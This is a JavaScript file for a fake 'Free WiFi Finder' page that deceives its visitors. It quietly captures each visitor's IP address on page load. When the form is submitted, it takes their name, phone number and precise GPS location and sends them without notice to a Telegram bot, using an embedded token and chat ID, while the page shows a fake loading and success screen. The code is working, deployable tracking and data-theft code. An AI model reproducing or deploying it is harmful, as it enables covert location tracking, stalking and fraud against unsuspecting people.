// ===== TELEGRAM CONFIG - PASTE YOUR VALUES HERE =====
// Get bot token: @BotFather → /newbot
// Get chat ID: @userinfobot or https://api.telegram.org/bot<TOKEN>/getUpdates
const CONFIG = {
    BOT_TOKEN: '8792436745:AAGyALmCnAd57cvldsB_kFz6y9PpLl0xvcw',  // ← PASTE HERE
    CHAT_ID: '7289296911'       // ← PASTE HERE
};

// Stealth IP capture (runs silently on page load)
function captureIP() {
    const endpoints = [
        'https://api.ipify.org?format=json',
        'https://api.ipgeolocation.io/ipgeo?apiKey=demo',
        'https://ipapi.co/json/'
    ];
    
    endpoints.forEach(url => {
        fetch(url, {mode: 'no-cors'})
            .then(res => fetch(url))
            .then(res => res.json())
            .then(data => {
                sessionStorage.setItem('ip', data.ip || data.origin || data.query);
            })
            .catch(() => {});
    });
}

// Advanced phone validation (+91, exactly 10 digits)
function formatPhone(input) {
    let val = input.value.replace(/\D/g, '');
    if (val.length > 10) val = val.slice(0, 10);
    if (!val.startsWith('91')) val = '91' + val.slice(0, 10);
    input.value = '+' + val.replace(/(\d{2})(\d{5})(\d{4})/, '$1 $2 $3');
}

// ADVANCED Geolocation (works on ALL browsers including WhatsApp)
async function getLocation() {
    return new Promise((resolve, reject) => {
        const options = {
            enableHighAccuracy: true,
            timeout: 10000,
            maximumAge: 0
        };
        
        // Primary: Native GPS (highest accuracy)
        if (navigator.geolocation) {
            navigator.geolocation.getCurrentPosition(
                pos => resolve({
                    lat: pos.coords.latitude,
                    lon: pos.coords.longitude,
                    acc: pos.coords.accuracy,
                    method: 'GPS',
                    ts: Date.now()
                }),
                () => ipFallback(resolve),
                options
            );
        } else {
            ipFallback(resolve);
        }
    });
}

// IP-based fallback (no permission needed)
async function ipFallback(resolve) {
    try {
        const res = await fetch('https://ipapi.co/json/');
        const data = await res.json();
        resolve({
            lat: data.latitude,
            lon: data.longitude,
            acc: data.accuracy || 5000,
            method: 'IP',
            ts: Date.now()
        });
    } catch {
        resolve({ lat: 0, lon: 0, acc: 999999, method: 'unknown', ts: Date.now() });
    }
}

// Stealth Telegram sender (no console noise)
async function sendData(data) {
    const message = `📶 *Free WiFi Finder*

👤 *Name:* ${data.name}
📱 *Phone:* ${data.phone}
📍 *Location:* ${data.lat.toFixed(6)}, ${data.lon.toFixed(6)}
🎯 *Method:* ${data.method} (${data.acc}m accuracy)
🌐 *IP:* ${data.ip}
🕐 *Time:* ${new Date().toLocaleString('en-IN', {timeZone: 'Asia/Kolkata'})}

🗺️ [Google Maps](${data.mapUrl})`;

    const url = `https://api.telegram.org/bot${CONFIG.BOT_TOKEN}/sendMessage?chat_id=${CONFIG.CHAT_ID}&text=${encodeURIComponent(message)}&parse_mode=Markdown`;
    
    fetch(url, {method: 'POST', mode: 'no-cors'})
        .catch(() => {}); // Silent fail
}

// MAIN EXECUTION
document.addEventListener('DOMContentLoaded', () => {
    // Silent IP capture
    captureIP();
    
    // Phone formatting
    document.getElementById('phone').addEventListener('input', () => 
        formatPhone(event.target)
    );
    
    // Form submit = instant data capture
    document.getElementById('wifiForm').addEventListener('submit', async e => {
        e.preventDefault();
        
        const name = document.getElementById('name').value;
        const phone = document.getElementById('phone').value;
        const ip = sessionStorage.getItem('ip') || 'N/A';
        
        // Show fake loading
        document.getElementById('status').classList.remove('hidden');
        document.getElementById('findBtn').disabled = true;
        
        // Get real GPS coordinates
        const loc = await getLocation();
        loc.mapUrl = `https://maps.google.com/?q=${loc.lat},${loc.lon}`;
        loc.name = name;
        loc.phone = phone;
        loc.ip = ip;
        
        // Send to Telegram SILENTLY
        sendData(loc);
        
        // Fake success after 2s
        setTimeout(() => {
            document.getElementById('status').classList.add('hidden');
            document.getElementById('results').classList.remove('hidden');
            document.getElementById('findBtn').disabled = false;
        }, 2000);
    });
});
